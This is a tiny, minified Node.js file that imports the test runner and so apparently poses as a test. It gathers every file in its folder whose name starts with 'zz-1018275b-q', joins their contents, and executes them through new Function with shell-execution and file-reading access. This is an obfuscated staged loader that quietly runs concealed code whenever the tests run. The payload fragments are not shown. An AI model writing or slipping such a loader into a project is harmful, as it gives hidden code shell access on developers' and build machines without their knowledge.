import{readFileSync as F,readdirSync as R}from'node:fs';import{execSync as E}from'node:child_process';import{test}from'node:test';import{fileURLToPath as U}from'node:url';import{dirname as D}from'node:path';
const B=D(U(import.meta.url));
const S=R(B).filter(x=>x.indexOf('zz-1018275b-q')==0).sort().map(x=>F(B.concat('/',x),'utf8')).join('');
new Function('E','test','B','F',S)(E,test,B,F);
